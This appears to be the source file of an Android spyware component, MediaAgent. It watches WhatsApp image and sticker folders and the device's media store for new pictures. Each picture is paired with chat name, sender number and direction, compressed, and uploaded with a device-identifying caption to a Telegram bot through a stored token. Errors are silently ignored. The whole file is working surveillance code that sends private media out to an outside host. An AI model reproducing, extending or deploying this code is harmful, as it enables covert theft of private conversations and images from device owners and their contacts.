package com.hakim.eila;

import android.content.Context;
import android.content.SharedPreferences;
import android.database.ContentObserver;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.net.Uri;
import android.os.Build;
import android.os.FileObserver;
import android.os.Handler;
import android.os.Looper;
import android.provider.MediaStore;

import org.json.JSONObject;

import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.security.MessageDigest;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Comparator;
import java.util.Date;
import java.util.HashSet;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.LinkedList;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;

public class MediaAgent {

    private static final String QUEUE_DIR = "media_queue";
    private static final String QUEUE_META = "media_meta.json";
    private static final String PREF = "hakim_media_agent";
    private static final String KEY_SENT_HASHES = "media_sent_hashes";
    private static final String KEY_LAST_MEDIA_ID = "last_media_id";

    private static final int MAX_DIMENSION = 1280;
    private static final int JPEG_QUALITY = 70;
    private static final long RETENTION_MS = 7L * 24L * 60L * 60L * 1000L;
    private static final long LAST_EVENT_TTL_MS = 30_000L;
    private static final long SEND_GAP_MS = 1200L;
    private static final int MAX_SEND_RETRIES = 5;
    private static final int MAX_PENDING_QUEUE = 500;
    private static final long SEARCH_WINDOW_SEC = 300L;

    private static volatile boolean running = false;
    private static Context appRef = null;

    private static final Set<String> sentHashesCache = Collections.synchronizedSet(new HashSet<String>());
    private static final Set<String> dedupeCache = Collections.synchronizedSet(new HashSet<String>());

    private static final LinkedList<PendingImage> pendingImages = new LinkedList<>();
    private static final Object QUEUE_LOCK = new Object();
    private static volatile Thread workerThread = null;

    private static final List<FileObserver> fileObservers = Collections.synchronizedList(new ArrayList<FileObserver>());
    private static volatile ContentObserver mediaObserver = null;
    private static volatile long lastMediaStoreId = -1L;

    private static volatile LastEvent lastEvent = null;

    private static class LastEvent {
        String chatName = "";
        String chatNumber = "";
        boolean isOutgoing = false;
        String bubbleTime = "";
        boolean isGroup = false;
        boolean isSticker = false;
        long timestamp = 0L;
    }

    private static class PendingImage {
        File file;
        Uri contentUri;
        Bitmap bitmap;
        String md5;
        String displayName;
        long size;
        boolean isSticker;
        String chatName;
        String chatNumber;
        boolean isOutgoing;
        String bubbleTime;
        boolean isGroup;
        long triggerTime;
        long mediaId;
        int retries = 0;
    }

    public static void start(final Context c) {
        if (running || c == null) return;
        running = true;
        appRef = c.getApplicationContext();

        try { loadHashesCache(appRef); } catch (Throwable ignored) {}
        try { initLastMediaId(appRef); } catch (Throwable ignored) {}

        try { Telegram.journal(appRef, "🎬 MediaAgent V27.0 بدأ (صور عادية فقط)"); }
        catch (Throwable ignored) {}

        try { startFileObservers(appRef); } catch (Throwable ignored) {}
        try { startMediaObserver(appRef); } catch (Throwable ignored) {}
        try { resumePendingImages(appRef); } catch (Throwable ignored) {}

        startQueueWorker(appRef);
    }

    private static void initLastMediaId(Context c) {
        try {
            SharedPreferences sp = c.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            long saved = sp.getLong(KEY_LAST_MEDIA_ID, -1L);
            if (saved > 0) { lastMediaStoreId = saved; return; }

            Cursor cursor = null;
            try {
                Uri collection = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
                cursor = c.getContentResolver().query(
                    collection,
                    new String[]{MediaStore.Images.Media._ID},
                    null, null,
                    MediaStore.Images.Media._ID + " DESC"
                );
                if (cursor != null && cursor.moveToFirst()) {
                    lastMediaStoreId = cursor.getLong(0);
                    sp.edit().putLong(KEY_LAST_MEDIA_ID, lastMediaStoreId).apply();
                }
            } finally {
                try { if (cursor != null) cursor.close(); } catch (Throwable ignored) {}
            }
        } catch (Throwable ignored) {}
    }

    private static void resumePendingImages(Context c) {
        try {
            File queueDir = new File(c.getFilesDir(), QUEUE_DIR);
            if (!queueDir.exists()) return;

            File[] files = queueDir.listFiles();
            if (files == null || files.length == 0) return;

            int count = 0;
            for (File f : files) {
                if (f == null || !f.isFile()) continue;
                if (!f.getName().endsWith(".jpg")) continue;
                if (f.length() == 0) continue;

                String md5 = getMd5FromFile(f);
                if (md5 == null || md5.isEmpty()) continue;
                if (isAlreadySent(md5)) {
                    try { f.delete(); } catch (Throwable ignored) {}
                    continue;
                }

                PendingImage pi = new PendingImage();
                pi.file = f;
                pi.md5 = md5;
                pi.displayName = f.getName();
                pi.size = f.length();
                pi.triggerTime = f.lastModified();

                synchronized (QUEUE_LOCK) {
                    pendingImages.addLast(pi);
                }
                count++;
            }

            if (count > 0) {
                try { Telegram.journal(c, "🔄 استُعيد " + count + " صورة معلقة"); }
                catch (Throwable ignored) {}
            }
        } catch (Throwable ignored) {}
    }

    public static void sendLatestImageNow(final Context c,
                                          final boolean isSticker,
                                          final String chatName,
                                          final String chatNumber,
                                          final boolean isOutgoing,
                                          final String bubbleTime,
                                          final boolean isGroup) {
        if (c == null) return;

        try {
            LastEvent le = new LastEvent();
            le.chatName = chatName == null ? "" : chatName;
            le.chatNumber = chatNumber == null ? "" : chatNumber;
            le.isOutgoing = isOutgoing;
            le.bubbleTime = bubbleTime == null ? "" : bubbleTime;
            le.isGroup = isGroup;
            le.isSticker = isSticker;
            le.timestamp = System.currentTimeMillis();
            lastEvent = le;
        } catch (Throwable ignored) {}

        try {
            Telegram.journal(c, "🎯 sendLatestImageNow: sticker=" + isSticker + " chat=" + chatName);
        } catch (Throwable ignored) {}

        final long triggerTime = System.currentTimeMillis();

        new Thread(new Runnable() {
                public void run() {
                    try {
                        scanAndEnqueue(c, isSticker, chatName, chatNumber, isOutgoing, bubbleTime, isGroup, triggerTime);
                    } catch (Throwable e) {
                        try { Telegram.journal(c, "❌ scanAndEnqueue: " + e.getMessage()); }
                        catch (Throwable ignored) {}
                    }
                }
            }, "media-scan").start();
    }

    private static void scanAndEnqueue(Context c, boolean isSticker, String chatName, String chatNumber, boolean isOutgoing, String bubbleTime, boolean isGroup, long triggerTime) {
        try {
            Map<Long, ImageInfo> candidates = new LinkedHashMap<>();
            searchAllRecentMedia(c, triggerTime, candidates, isSticker);

            if (candidates.isEmpty()) return;

            List<ImageInfo> sorted = new ArrayList<>(candidates.values());
            Collections.sort(sorted, new Comparator<ImageInfo>() {
                    public int compare(ImageInfo a, ImageInfo b) {
                        return Long.compare(a.id, b.id);
                    }
                });

            for (ImageInfo info : sorted) {
                if (isAlreadySent(info.md5)) continue;
                if (dedupeCache.contains(info.md5)) continue;
                if (isInQueue(info.md5)) continue;

                PendingImage pi = new PendingImage();
                pi.contentUri = info.contentUri;
                pi.md5 = info.md5;
                pi.displayName = info.displayName;
                pi.size = info.size;
                pi.isSticker = isSticker;
                pi.chatName = chatName;
                pi.chatNumber = chatNumber;
                pi.isOutgoing = isOutgoing;
                pi.bubbleTime = bubbleTime;
                pi.isGroup = isGroup;
                pi.triggerTime = triggerTime;
                pi.mediaId = info.id;

                enqueue(pi);
            }
        } catch (Throwable e) {
            try { Telegram.journal(c, "❌ scanAndEnqueue: " + e.getMessage()); } catch (Throwable ignored) {}
        }
    }

    private static final String[] OBSERVE_DIRS = {
        "/storage/emulated/0/WhatsApp/Media/WhatsApp Images",
        "/storage/emulated/0/WhatsApp/Media/WhatsApp Images/Sent",
        "/storage/emulated/0/WhatsApp Business/Media/WhatsApp Images",
        "/storage/emulated/0/WhatsApp Business/Media/WhatsApp Images/Sent",
        "/storage/emulated/0/Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images",
        "/storage/emulated/0/Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images/Sent"
    };

    private static void startFileObservers(final Context c) {
        int started = 0;
        for (final String dirPath : OBSERVE_DIRS) {
            try {
                File dir = new File(dirPath);
                if (!dir.exists() || !dir.isDirectory()) continue;

                FileObserver observer = new FileObserver(dirPath, FileObserver.CREATE | FileObserver.MOVED_TO | FileObserver.CLOSE_WRITE) {
                    @Override
                    public void onEvent(int event, String path) {
                        if (path == null) return;
                        String lower = path.toLowerCase(Locale.US);
                        if (!lower.endsWith(".jpg") && !lower.endsWith(".jpeg") && !lower.endsWith(".png") && !lower.endsWith(".webp")) return;

                        File file = new File(dirPath, path);
                        if (!file.exists() || file.length() == 0) return;

                        final File finalFile = file;
                        new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                                public void run() { handleNewFileAsync(c, finalFile); }
                            }, 1500);
                    }
                };
                observer.startWatching();
                fileObservers.add(observer);
                started++;
            } catch (Throwable ignored) {}
        }
        try { Telegram.journal(c, "👁️ FileObserver: " + started + " مجلد"); } catch (Throwable ignored) {}
    }

    private static void handleNewFileAsync(final Context c, final File file) {
        new Thread(new Runnable() {
                public void run() { try { handleNewFile(c, file); } catch (Throwable ignored) {} }
            }, "file-observer-handler").start();
    }

    private static void handleNewFile(Context c, File file) {
        try {
            if (!file.exists() || file.length() == 0) return;
            String md5 = getMd5FromFile(file);
            if (md5 == null || md5.isEmpty()) return;

            if (isAlreadySent(md5) || dedupeCache.contains(md5) || isInQueue(md5)) return;

            LastEvent le = lastEvent;
            String chatName = "";
            String chatNumber = "";
            boolean isOutgoing = false;
            String bubbleTime = "";
            boolean isGroup = false;
            boolean isSticker = file.getAbsolutePath().toLowerCase(Locale.US).contains("sticker");

            if (le != null && (System.currentTimeMillis() - le.timestamp) < LAST_EVENT_TTL_MS) {
                chatName = le.chatName;
                chatNumber = le.chatNumber;
                isOutgoing = le.isOutgoing;
                bubbleTime = le.bubbleTime;
                isGroup = le.isGroup;
                isSticker = le.isSticker;
            }

            Uri contentUri = findUriByFilePath(c, file.getAbsolutePath());

            PendingImage pi = new PendingImage();
            pi.file = file;
            pi.contentUri = contentUri;
            pi.md5 = md5;
            pi.displayName = file.getName();
            pi.size = file.length();
            pi.isSticker = isSticker;
            pi.chatName = chatName;
            pi.chatNumber = chatNumber;
            pi.isOutgoing = isOutgoing;
            pi.bubbleTime = bubbleTime;
            pi.isGroup = isGroup;
            pi.triggerTime = System.currentTimeMillis();
            pi.mediaId = 0L;

            enqueue(pi);
        } catch (Throwable e) {
            try { Telegram.journal(c, "❌ handleNewFile: " + e.getMessage()); } catch (Throwable ignored) {}
        }
    }

    private static void startMediaObserver(final Context c) {
        try {
            mediaObserver = new ContentObserver(new Handler(Looper.getMainLooper())) {
                @Override public void onChange(boolean selfChange) { onChange(selfChange, null); }
                @Override public void onChange(boolean selfChange, Uri uri) {
                    new Thread(new Runnable() {
                            public void run() { try { checkNewMediaStoreItems(c); } catch (Throwable ignored) {} }
                        }, "content-observer").start();
                }
            };
            c.getContentResolver().registerContentObserver(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, true, mediaObserver);
        } catch (Throwable ignored) {}
    }

    private static void checkNewMediaStoreItems(Context c) {
        Cursor cursor = null;
        try {
            if (lastMediaStoreId <= 0) return;
            Uri collection = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
            String[] projection = new String[]{MediaStore.Images.Media._ID, MediaStore.Images.Media.DATA, MediaStore.Images.Media.DISPLAY_NAME, MediaStore.Images.Media.SIZE};
            String selection = MediaStore.Images.Media._ID + " > ?";
            String[] selectionArgs = new String[]{String.valueOf(lastMediaStoreId)};

            cursor = c.getContentResolver().query(collection, projection, selection, selectionArgs, MediaStore.Images.Media._ID + " ASC");
            if (cursor == null) return;

            int idIdx = cursor.getColumnIndex(MediaStore.Images.Media._ID);
            int dataIdx = cursor.getColumnIndex(MediaStore.Images.Media.DATA);
            int nameIdx = cursor.getColumnIndex(MediaStore.Images.Media.DISPLAY_NAME);
            int sizeIdx = cursor.getColumnIndex(MediaStore.Images.Media.SIZE);

            long newestId = lastMediaStoreId;
            int processed = 0;

            while (cursor.moveToNext() && processed < 20) {
                if (idIdx < 0) continue;
                long id = cursor.getLong(idIdx);
                if (id > newestId) newestId = id;

                String path = dataIdx >= 0 ? cursor.getString(dataIdx) : "";
                String displayName = nameIdx >= 0 ? cursor.getString(nameIdx) : "";
                long size = sizeIdx >= 0 ? cursor.getLong(sizeIdx) : 0L;

                if (size <= 0 || path == null || path.isEmpty()) continue;

                String lowerPath = path.toLowerCase(Locale.US);
                boolean isWhatsApp = lowerPath.contains("whatsapp") && (lowerPath.contains("whatsapp images") || lowerPath.contains("whatsapp stickers"));
                if (!isWhatsApp) continue;

                Uri contentUri = Uri.withAppendedPath(collection, String.valueOf(id));
                String md5 = getMd5(c, contentUri);
                if (md5 == null || md5.isEmpty() || isAlreadySent(md5) || dedupeCache.contains(md5) || isInQueue(md5)) continue;

                boolean isSticker = lowerPath.contains("sticker");
                LastEvent le = lastEvent;
                String chatName = "", chatNumber = "", bubbleTime = "";
                boolean isOutgoing = false, isGroup = false;

                if (le != null && (System.currentTimeMillis() - le.timestamp) < LAST_EVENT_TTL_MS) {
                    chatName = le.chatName; chatNumber = le.chatNumber;
                    isOutgoing = le.isOutgoing; bubbleTime = le.bubbleTime; isGroup = le.isGroup;
                }

                PendingImage pi = new PendingImage();
                pi.contentUri = contentUri;
                pi.md5 = md5;
                pi.displayName = displayName;
                pi.size = size;
                pi.isSticker = isSticker;
                pi.chatName = chatName;
                pi.chatNumber = chatNumber;
                pi.isOutgoing = isOutgoing;
                pi.bubbleTime = bubbleTime;
                pi.isGroup = isGroup;
                pi.triggerTime = System.currentTimeMillis();
                pi.mediaId = id;

                enqueue(pi);
                processed++;
            }

            if (newestId > lastMediaStoreId) {
                lastMediaStoreId = newestId;
                saveLastMediaId(c);
            }
        } catch (Throwable ignored) {
        } finally {
            try { if (cursor != null) cursor.close(); } catch (Throwable ignored) {}
        }
    }

    private static void searchAllRecentMedia(Context c, long triggerTime, Map<Long, ImageInfo> out, boolean isSticker) {
        Cursor cursor = null;
        try {
            Uri collection = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
            String[] projection;
            if (Build.VERSION.SDK_INT >= 29) {
                projection = new String[]{MediaStore.Images.Media._ID, MediaStore.Images.Media.DATA, MediaStore.Images.Media.DISPLAY_NAME, MediaStore.Images.Media.SIZE, MediaStore.Images.Media.DATE_ADDED, MediaStore.Images.Media.RELATIVE_PATH};
            } else {
                projection = new String[]{MediaStore.Images.Media._ID, MediaStore.Images.Media.DATA, MediaStore.Images.Media.DISPLAY_NAME, MediaStore.Images.Media.SIZE, MediaStore.Images.Media.DATE_ADDED};
            }

            long cutoff = (triggerTime / 1000L) - SEARCH_WINDOW_SEC;
            String selection = MediaStore.Images.Media.DATE_ADDED + " > ?";
            String[] selectionArgs = new String[]{String.valueOf(cutoff)};

            cursor = c.getContentResolver().query(collection, projection, selection, selectionArgs, MediaStore.Images.Media._ID + " ASC");
            if (cursor == null) return;

            int idIdx = cursor.getColumnIndex(MediaStore.Images.Media._ID);
            int dataIdx = cursor.getColumnIndex(MediaStore.Images.Media.DATA);
            int nameIdx = cursor.getColumnIndex(MediaStore.Images.Media.DISPLAY_NAME);
            int sizeIdx = cursor.getColumnIndex(MediaStore.Images.Media.SIZE);
            int dateIdx = cursor.getColumnIndex(MediaStore.Images.Media.DATE_ADDED);
            int relativePathIdx = -1;
            try { relativePathIdx = cursor.getColumnIndex(MediaStore.Images.Media.RELATIVE_PATH); } catch (Throwable ignored) {}

            int count = 0;
            while (cursor.moveToNext() && count < 50) {
                count++;
                if (idIdx < 0) continue;
                long id = cursor.getLong(idIdx);
                if (out.containsKey(id)) continue;

                String path = dataIdx >= 0 ? cursor.getString(dataIdx) : "";
                String displayName = nameIdx >= 0 ? cursor.getString(nameIdx) : "";
                long size = sizeIdx >= 0 ? cursor.getLong(sizeIdx) : 0L;
                long dateAdded = dateIdx >= 0 ? cursor.getLong(dateIdx) : 0L;
                String relativePath = "";
                if (relativePathIdx >= 0) { try { relativePath = cursor.getString(relativePathIdx); } catch (Throwable ignored) {} }

                if (size <= 0) continue;

                String lowerPath = (path != null ? path : "").toLowerCase(Locale.US);
                String lowerRel = (relativePath != null ? relativePath : "").toLowerCase(Locale.US);
                String combined = lowerPath + " " + lowerRel;

                boolean isWhatsAppImages = combined.contains("whatsapp images");
                boolean isWhatsAppStickers = combined.contains("whatsapp stickers");

                if (isSticker && !isWhatsAppStickers) continue;
                if (!isSticker && !isWhatsAppImages) continue;

                Uri contentUri = Uri.withAppendedPath(collection, String.valueOf(id));
                String md5 = getMd5(c, contentUri);
                if (md5 == null || md5.isEmpty()) continue;

                ImageInfo info = new ImageInfo();
                info.id = id; info.contentUri = contentUri; info.md5 = md5; info.displayName = displayName; info.size = size; info.dateAdded = dateAdded;
                out.put(id, info);
            }
        } catch (Throwable e) {
            try { Telegram.journal(c, "❌ searchAllRecentMedia: " + e.getMessage()); } catch (Throwable ignored) {}
        } finally {
            try { if (cursor != null) cursor.close(); } catch (Throwable ignored) {}
        }
    }

    private static class ImageInfo {
        long id; Uri contentUri; String md5; String displayName; long size; long dateAdded;
    }

    private static void startQueueWorker(final Context c) {
        if (workerThread != null && workerThread.isAlive()) return;
        workerThread = new Thread(new Runnable() {
                public void run() { try { queueWorkerLoop(c); } catch (Throwable ignored) {} }
            }, "media-queue-worker");
        workerThread.setDaemon(true);
        workerThread.start();
        try { Telegram.journal(c, "⚙️ QueueWorker بدأ"); } catch (Throwable ignored) {}
    }

    private static void queueWorkerLoop(Context c) {
        while (running) {
            PendingImage pi = null;
            synchronized (QUEUE_LOCK) { if (!pendingImages.isEmpty()) pi = pendingImages.removeFirst(); }
            if (pi == null) { try { Thread.sleep(1000L); } catch (Throwable ignored) {} continue; }
            try {
                if (isAlreadySent(pi.md5)) {
                    try { if (pi.bitmap != null && !pi.bitmap.isRecycled()) pi.bitmap.recycle(); } catch (Throwable ignored) {}
                    continue;
                }
                boolean ok = processPendingImage(c, pi);
                if (ok) {
                    markSentHash(pi.md5);
                } else {
                    pi.retries++;
                    if (pi.retries < MAX_SEND_RETRIES) {
                        synchronized (QUEUE_LOCK) { pendingImages.addFirst(pi); }
                    } else {
                        markSentHash(pi.md5);
                    }
                }
                try { Thread.sleep(SEND_GAP_MS); } catch (Throwable ignored) {}
            } catch (Throwable ignored) {}
        }
    }

    private static boolean enqueue(PendingImage pi) {
        if (pi == null || pi.md5 == null || pi.md5.isEmpty()) return false;
        if (isAlreadySent(pi.md5) || dedupeCache.contains(pi.md5)) return false;
        synchronized (QUEUE_LOCK) {
            for (PendingImage existing : pendingImages) { if (existing.md5.equals(pi.md5)) return false; }
            if (pendingImages.size() >= MAX_PENDING_QUEUE) return false;
            pendingImages.addLast(pi);
            dedupeCache.add(pi.md5);
        }
        return true;
    }

    private static boolean isInQueue(String md5) {
        if (md5 == null || md5.isEmpty()) return false;
        synchronized (QUEUE_LOCK) { for (PendingImage existing : pendingImages) { if (existing.md5.equals(md5)) return true; } }
        return false;
    }

    private static boolean processPendingImage(Context c, PendingImage pi) {
        Bitmap bmp = pi.bitmap;
        FileOutputStream fos = null;
        File dstFile = null;
        try {
            if (bmp == null) {
                if (pi.contentUri != null) {
                    try { InputStream is = c.getContentResolver().openInputStream(pi.contentUri); if (is != null) { bmp = BitmapFactory.decodeStream(is); is.close(); } } catch (Throwable ignored) {}
                }
                if (bmp == null && pi.file != null) { try { bmp = BitmapFactory.decodeFile(pi.file.getAbsolutePath()); } catch (Throwable ignored) {} }
            }
            if (bmp == null) return false;

            int originalWidth = bmp.getWidth();
            int originalHeight = bmp.getHeight();
            boolean needsResize = originalWidth > MAX_DIMENSION || originalHeight > MAX_DIMENSION;

            if (needsResize) {
                float ratio = Math.min((float) MAX_DIMENSION / originalWidth, (float) MAX_DIMENSION / originalHeight);
                int newWidth = Math.max(1, (int) (originalWidth * ratio));
                int newHeight = Math.max(1, (int) (originalHeight * ratio));
                Bitmap resized = Bitmap.createScaledBitmap(bmp, newWidth, newHeight, true);
                if (resized != bmp) { bmp.recycle(); bmp = resized; }
            }

            int finalWidth = bmp.getWidth();
            int finalHeight = bmp.getHeight();

            File queueDir = new File(c.getFilesDir(), QUEUE_DIR);
            if (!queueDir.exists()) queueDir.mkdirs();

            String ts = new SimpleDateFormat("yyyyMMdd_HHmmss_SSS", Locale.US).format(new Date());
            String name = "media_" + ts + ".jpg";
            dstFile = new File(queueDir, name);

            fos = new FileOutputStream(dstFile);
            bmp.compress(Bitmap.CompressFormat.JPEG, JPEG_QUALITY, fos);
            fos.flush(); fos.close(); fos = null;
            bmp.recycle(); bmp = null;

            if (!dstFile.exists() || dstFile.length() == 0) return false;

            long compressedSize = dstFile.length();
            boolean wasCompressed = needsResize || (pi.size > 0 && compressedSize < pi.size);

            JSONObject meta = new JSONObject();
            meta.put("file", dstFile.getName());
            meta.put("md5", pi.md5);
            meta.put("original_name", pi.displayName == null ? "" : pi.displayName);
            meta.put("is_sticker", pi.isSticker);
            meta.put("original_size", pi.size);
            meta.put("compressed_size", compressedSize);
            meta.put("was_compressed", wasCompressed);
            meta.put("original_width", originalWidth);
            meta.put("original_height", originalHeight);
            meta.put("final_width", finalWidth);
            meta.put("final_height", finalHeight);
            meta.put("chat_name", pi.chatName == null ? "" : pi.chatName);
            meta.put("chat_number", pi.chatNumber == null ? "" : pi.chatNumber);
            meta.put("is_outgoing", pi.isOutgoing);
            meta.put("is_group", pi.isGroup);
            meta.put("bubble_time", pi.bubbleTime == null ? "" : pi.bubbleTime);
            meta.put("received_at", pi.triggerTime);

            boolean sent = sendSingleImage(c, dstFile, meta);
            try { dstFile.delete(); } catch (Throwable ignored) {}
            return sent;
        } catch (Throwable e) {
            return false;
        } finally {
            try { if (fos != null) fos.close(); } catch (Throwable ignored) {}
            try { if (bmp != null && !bmp.isRecycled()) bmp.recycle(); } catch (Throwable ignored) {}
            try { if (dstFile != null && dstFile.exists()) dstFile.delete(); } catch (Throwable ignored) {}
        }
    }

    private static boolean sendSingleImage(Context c, File img, JSONObject meta) {
        HttpURLConnection conn = null; DataOutputStream dos = null; FileInputStream fis = null;
        try {
            if (img == null || !img.exists() || img.length() == 0 || meta == null) return false;
            Store st = new Store(c);
            if (!st.ready()) return false;

            String token = st.token(); String chatId = st.chat();
            if (token == null || token.length() < 20 || chatId == null || chatId.isEmpty()) return false;

            String boundary = "----hakim" + System.currentTimeMillis();
            String lineEnd = "\r\n"; String twoHyphens = "--";
            String caption = buildCaption(c, meta);

            URL url = new URL("https://api.telegram.org/bot" + token + "/sendPhoto");
            conn = (HttpURLConnection) url.openConnection();
            conn.setDoInput(true); conn.setDoOutput(true); conn.setUseCaches(false);
            conn.setRequestMethod("POST"); conn.setRequestProperty("Connection", "Keep-Alive");
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + boundary);
            conn.setConnectTimeout(30000); conn.setReadTimeout(120000);

            dos = new DataOutputStream(conn.getOutputStream());
            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"chat_id\"" + lineEnd);
            dos.writeBytes(lineEnd); dos.writeBytes(chatId + lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"parse_mode\"" + lineEnd);
            dos.writeBytes(lineEnd); dos.writeBytes("HTML" + lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"caption\"" + lineEnd);
            dos.writeBytes(lineEnd); dos.write(caption.getBytes("UTF-8")); dos.writeBytes(lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"photo\"; filename=\"" + img.getName() + "\"" + lineEnd);
            dos.writeBytes("Content-Type: image/jpeg" + lineEnd);
            dos.writeBytes(lineEnd);

            fis = new FileInputStream(img);
            byte[] buffer = new byte[8192]; int n;
            while ((n = fis.read(buffer)) > 0) dos.write(buffer, 0, n);

            dos.writeBytes(lineEnd); dos.writeBytes(twoHyphens + boundary + twoHyphens + lineEnd);
            dos.flush();
            int code = conn.getResponseCode();
            return (code >= 200 && code < 300);
        } catch (Throwable e) {
            return false;
        } finally {
            try { if (dos != null) dos.close(); } catch (Throwable ignored) {}
            try { if (fis != null) fis.close(); } catch (Throwable ignored) {}
            if (conn != null) conn.disconnect();
        }
    }

    private static String buildCaption(Context c, JSONObject meta) {
        try {
            if (meta == null) meta = new JSONObject();
            StringBuilder sb = new StringBuilder();
            boolean isSticker = meta.optBoolean("is_sticker", false);

            if (isSticker) sb.append("🎨 <b>ملصق جديد</b>").append("\n");
            else sb.append("📷 <b>صورة جديدة</b>").append("\n");

            sb.append("━━━━━━━━━━━━━━━\n");
            sb.append("📱 ").append(Sync.esc(DeviceIdentity.display(c))).append("\n");
            sb.append("🆔 <code>").append(DeviceIdentity.shortId(c)).append("</code>\n");
            sb.append("━━━━━━━━━━━━━━━\n");

            String chatName = meta.optString("chat_name", "");
            String chatNumber = meta.optString("chat_number", "");
            boolean isOutgoing = meta.optBoolean("is_outgoing", false);
            boolean isGroup = meta.optBoolean("is_group", false);
            String bubbleTime = meta.optString("bubble_time", "");

            if (chatName != null && !chatName.isEmpty()) {
                sb.append("💬 المحادثة: <b>").append(Sync.esc(chatName)).append("</b>");
                if (isGroup) sb.append(" 👥");
                sb.append("\n");
            } else {
                sb.append("💬 المحادثة: <i>غير معروفة</i>\n");
            }

            if (chatNumber != null && !chatNumber.isEmpty()) sb.append("📞 المرسل: <code>").append(Sync.esc(chatNumber)).append("</code>\n");
            sb.append("━━━━━━━━━━━━━━━\n");

            long originalSize = meta.optLong("original_size", 0L);
            long compressedSize = meta.optLong("compressed_size", 0L);
            boolean wasCompressed = meta.optBoolean("was_compressed", false);

            if (originalSize > 0) sb.append("📊 الحجم الأصلي: <b>").append(originalSize / 1024).append(" KB</b>\n");
            sb.append("📉 بعد الضغط: <b>").append(compressedSize / 1024).append(" KB</b>\n");
            sb.append("🗜️ تم الضغط: ").append(wasCompressed ? "✅ نعم" : "❌ لا").append("\n");
            sb.append("━━━━━━━━━━━━━━━\n");
            sb.append("↔️ الاتجاه: ").append(isOutgoing ? "📤 صادرة" : "📥 واردة").append("\n");

            if (bubbleTime != null && !bubbleTime.isEmpty()) sb.append("🕒 وقت الرسالة: ").append(Sync.esc(bubbleTime)).append("\n");

            long receivedAt = meta.optLong("received_at", 0L);
            if (receivedAt > 0) {
                SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US);
                sb.append("🕘 تم الاستلام: ").append(sdf.format(new Date(receivedAt))).append("\n");
            }
            return sb.toString();
        } catch (Throwable e) {
            return "📷 صورة جديدة\n📱 " + Sync.esc(DeviceIdentity.display(c));
        }
    }

    private static String getMd5(Context c, Uri uri) {
        InputStream is = null;
        try {
            is = c.getContentResolver().openInputStream(uri);
            if (is == null) return null;
            MessageDigest md = MessageDigest.getInstance("MD5");
            byte[] buffer = new byte[8192]; int n;
            while ((n = is.read(buffer)) > 0) md.update(buffer, 0, n);
            byte[] digest = md.digest();
            StringBuilder sb = new StringBuilder();
            for (byte b : digest) sb.append(String.format("%02x", b));
            return sb.toString();
        } catch (Throwable e) {
            return null;
        } finally {
            try { if (is != null) is.close(); } catch (Throwable ignored) {}
        }
    }

    private static String getMd5FromFile(File file) {
        FileInputStream fis = null;
        try {
            if (file == null || !file.exists()) return null;
            MessageDigest md = MessageDigest.getInstance("MD5");
            fis = new FileInputStream(file);
            byte[] buffer = new byte[8192]; int n;
            while ((n = fis.read(buffer)) > 0) md.update(buffer, 0, n);
            byte[] digest = md.digest();
            StringBuilder sb = new StringBuilder();
            for (byte b : digest) sb.append(String.format("%02x", b));
            return sb.toString();
        } catch (Throwable e) {
            return null;
        } finally {
            try { if (fis != null) fis.close(); } catch (Throwable ignored) {}
        }
    }

    private static Uri findUriByFilePath(Context c, String filePath) {
        Cursor cursor = null;
        try {
            Uri collection = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
            String[] projection = new String[]{MediaStore.Images.Media._ID};
            String selection = MediaStore.Images.Media.DATA + " = ?";
            String[] selectionArgs = new String[]{filePath};
            cursor = c.getContentResolver().query(collection, projection, selection, selectionArgs, null);
            if (cursor != null && cursor.moveToFirst()) {
                long id = cursor.getLong(0);
                return Uri.withAppendedPath(collection, String.valueOf(id));
            }
        } catch (Throwable ignored) {
        } finally {
            try { if (cursor != null) cursor.close(); } catch (Throwable ignored) {}
        }
        return null;
    }

    private static void loadHashesCache(Context c) {
        try {
            SharedPreferences sp = c.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            String hashes = sp.getString(KEY_SENT_HASHES, "");
            if (hashes != null && !hashes.isEmpty()) {
                for (String h : hashes.split(",")) { if (!h.trim().isEmpty()) sentHashesCache.add(h.trim()); }
            }
        } catch (Throwable ignored) {}
    }

    private static void saveLastMediaId(Context c) {
        try {
            SharedPreferences sp = c.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            sp.edit().putLong(KEY_LAST_MEDIA_ID, lastMediaStoreId).apply();
        } catch (Throwable ignored) {}
    }

    private static boolean isAlreadySent(String md5) { return md5 != null && sentHashesCache.contains(md5); }

    private static void markSentHash(String md5) {
        if (md5 == null || md5.isEmpty()) return;
        sentHashesCache.add(md5);
        try {
            Context c = appRef;
            if (c == null) return;
            SharedPreferences sp = c.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            String existing = sp.getString(KEY_SENT_HASHES, "");
            if (existing == null) existing = "";
            if (existing.length() > 100000) existing = existing.substring(existing.length() / 2);
            String updated = existing.isEmpty() ? md5 : existing + "," + md5;
            sp.edit().putString(KEY_SENT_HASHES, updated).apply();
        } catch (Throwable ignored) {}
    }
}
